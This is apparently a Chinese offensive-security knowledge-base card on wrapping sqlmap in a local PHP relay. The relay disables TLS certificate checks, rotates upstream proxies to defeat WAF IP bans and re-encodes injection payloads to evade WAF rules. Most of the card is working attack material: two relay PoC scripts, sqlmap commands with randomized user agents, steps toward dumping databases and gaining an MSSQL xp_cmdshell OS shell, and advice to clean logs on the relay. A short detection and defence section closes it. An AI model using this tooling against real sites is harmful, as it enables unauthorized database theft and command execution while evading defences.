---
id: web-generic-sqli-sqlmap-relay-waf-ssl-bypass
title: sqlmap 中转脚本绕过 SSL 证书错误与 WAF IP 封禁：本地转发 + 上游代理池 + 自定义编码
type: scenario
domain: web
path: web/generic/sqli
technique: sqlmap-relay-script-waf-ssl-bypass
tags:
- sqli
- sqlmap
- relay
- waf-bypass
- ssl
- proxy-pool
- post-injection
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V876
  verified_at: '2026-11-16T21:02:27+08:00'
  notes: 已对照原文及15张图核对：SSL报错→PHP curl中转（不校验证书）+ CURLOPT_PROXY 上游代理解决封IP；原码 str_replace 编码与 POST 长度布尔变体、MSSQL DBA --os-shell xp_cmdshell 均一致；dedup 最高候选 raw-tcp-login-relay-proxy 为裸TCP中转，非同链；PoC 未实测
url: /docs/web/generic/sqli/web-generic-sqli-sqlmap-relay-waf-ssl-bypass/
draft: false
kb_aliases:
- sqlmap 中转注入
- zhongzhuan.php 转发
- sqlmap can't establish SSL connection
- sqlmap 代理池中转
- POST 型中转注入
---

## 一句话结论

sqlmap 直连目标报 `can't establish SSL connection`（证书无效/自签名），或直连扫描很快被 WAF 按源 IP 封禁时，可先在本地搭一个中转脚本接收 sqlmap 的注入参数，脚本按需变换编码，再用不校验证书的 curl、经上游代理池请求真实目标并回传响应；sqlmap 只与本地中转交互，从而同时解决证书校验、IP 封禁与 payload 编码三个问题。

## 原理

- **证书问题**：sqlmap 与目标做 TLS 握手时遇到自签名/过期/域名不匹配的证书会直接报 `can't establish SSL connection` 并退出，且没有关闭证书校验的参数。把目标请求下沉到中转脚本里的 curl，设置 `CURLOPT_SSL_VERIFYPEER=false` 与 `CURLOPT_SSL_VERIFYHOST=false` 跳过校验，再把响应体原样打印给 sqlmap，sqlmap 的布尔/报错/时间检测就在这份响应上正常成立。
- **IP 封禁问题**：WAF 按源 IP 封禁后，直接让 sqlmap 走 `--proxy` 不可行——代理服务器无法访问攻击者本地（127.0.0.1）的中转脚本。把代理设置下沉到中转脚本的 curl（`CURLOPT_PROXY/CURLOPT_PROXYPORT`），链路变为「sqlmap → 本地中转 → 上游代理 → 目标」，目标只看到代理出口 IP，配合代理池轮换即可在封 IP 的环境里持续扫描。
- **编码变换问题**：中转脚本是一个可控的变换层，可对 sqlmap 传来的语句做 `str_replace` 类改写（空格换 `/**/` 注释、`=` 换 `%3D`、空格换 `%20`），相当于在 sqlmap 的 tamper 之外再加一层自定义传输编码，随实战 WAF 规则调整。
- **响应对齐**：脚本 `print_r/echo` 目标响应体即可保持 sqlmap 的原有判读；若目标页面含动态内容，可用响应长度比较（如 `strlen($output)==2846` 输出 1 否则 2）把它归一化成稳定的布尔 oracle。
- 之所以成立，是因为注入语义取决于目标参数最终是否被拼接进 SQL 并执行，与经过几层 HTTP 转发无关；中转只改变传输路径与字节形态，不改变 SQL 语义。

## 触发条件

- 目标注入点位于 HTTPS 站点且证书无效/自签名，sqlmap 直连报 `can't establish SSL connection`；
- 或目标前有 WAF/IPS，直连扫描被按源 IP 封禁/限速；
- 攻击者有一个可控脚本执行环境（本地或 VPS 上的 PHP/Python 等）以及可用的上游代理或代理池；
- 目标参数可被脚本稳定地拼进 GET 或 POST 请求，且未强制 TLS 客户端证书（双向认证）。

## 利用步骤

1. sqlmap 直连目标，确认报 SSL 错误或很快被 WAF 封 IP。
2. 在本地写中转脚本（参考 PoC），先浏览器手工访问 `zhongzhuan.php?x=1`，确认能回显目标页面。
3. sqlmap 指向本地中转参数：`python2 sqlmap.py -u "http://127.0.0.1/zhongzhuan.php?x=1"`；调试阶段可加 `--proxy=http://127.0.0.1:8080` 配合 Burp 观察 sqlmap 发出的原始 payload 与中转后的流量。
4. 观察目标回显，按需在中转脚本里加 `str_replace` 编码（空格→`/**/`、`=`→`%3D` 等），避免注入语句被 WAF 规则命中。
5. 直连仍被封时，给中转脚本加 `CURLOPT_PROXY` 上游代理（可接代理池轮换），sqlmap 侧保持 `--delay=1 --random-agent` 降速。
6. 跑通注入类后按常规流程拖库；若后端为 MSSQL 且当前用户为 DBA，可继续 `--os-shell` 开启 xp_cmdshell 执行系统命令（见关联卡）。

## PoC

GET 型中转脚本（PHP，跳过证书校验 + 上游代理 + 自定义编码）：

```php
<?php
set_time_limit(0);
$id = $_GET["id"];
$id = str_replace(" ", "/**/", $id);   // 空格转注释，按 WAF 规则调整
$id = str_replace("=", "%3D", $id);    // 等号转义
$url = "http://target/?daxxtae=null&parame=" . $id;
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);  // 不校验证书
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);  // 不校验主机名
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_PROXY, 'proxy.example.com'); // 上游代理，可换代理池
curl_setopt($ch, CURLOPT_PROXYPORT, '8080');
$output = curl_exec($ch);
curl_close($ch);
print_r($output);
```

```bash
python2 sqlmap.py -u "http://127.0.0.1/zhongzhuan.php?id=1" --batch --delay=1 --random-agent
```

POST 型中转变体（payload 由 `s` 参数传入，urlencode 后拼进登录表单，返回长度做布尔 oracle）：

```php
<?php
$url = "http://target/sqli/Less-11/index.php";
$sql = $_GET['s'];
$s = urlencode($sql);
$params = "uname=admin" . $s . "&passwd=aa";
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
$output = curl_exec($ch);
curl_close($ch);
echo (strlen($output) == 2846) ? "1" : "2";  // 长度归一化为布尔值
```

```bash
python2 sqlmap.py -u "http://127.0.0.1/zhongzhuan.php?s=1" --dbms "mysql" --dbs --batch
```

说明：以上为原文靶场链路的结构化复现，未在本机执行；仅用于授权测试，长度阈值需按实际响应校准。

## 变体与关联

- **POST 型中转**：把注入点从 GET 参数换成 POST 表单字段，脚本内固定其他表单字段、只把 sqlmap 传入的语句 urlencode 后拼入目标字段；响应有动态内容时用长度/md5 比对替代直接回显，给 sqlmap 提供布尔差异。
- **代理池轮换**：被封 IP 的环境可在中转脚本里随机选取上游代理（或轮询列表），sqlmap 本身不加代理，避免代理无法回连本地中转的问题。
- **关联**：[[web-generic-sqli-raw-tcp-login-relay-proxy]]（非 HTTP 裸 TCP 服务的同类中转思路）；[[web-generic-sqli-sqlmap-tamper-chain-waf-bypass]]（sqlmap 内置 tamper 组合，可与中转编码叠加）；[[web-generic-sqli-mssql-stacked-xp-cmdshell]]（中转打通后 MSSQL DBA 的 xp_cmdshell 利用）；[[tools-sqlmap-os-shell-stager-upload-file-write-webshell-fallback]]（os-shell 无回显时的文件写兜底）。
- **边界**：WAF 若按请求行为/特征而非 IP 封禁，换出口 IP 无效，需要叠加编码变换、降速与 tamper；目标启用 TLS 双向认证时跳过校验仍无法握手；中转脚本自身可能被当作攻击基础设施暴露，注意访问控制与日志清理。

## 检测与防御

- **检测**：目标侧出现同一注入参数在短时间内来自大量不同出口 IP、请求间隔呈固定延迟（`--delay` 特征）、UA 随机且与业务不符；中转主机出现持续指向单一目标的 HTTPS 出站流量，且 curl 默认 UA/缺少正常浏览器头部。
- **防御**：WAF 结合行为与语义检测（参数结构、SQL 语法树），而非仅按源 IP 封禁；对异常高频、固定间隔的探测做挑战页/限速；证书使用可信 CA 签发并正确配置域名；对数据库访问层参数化改造，消除注入入口本身。
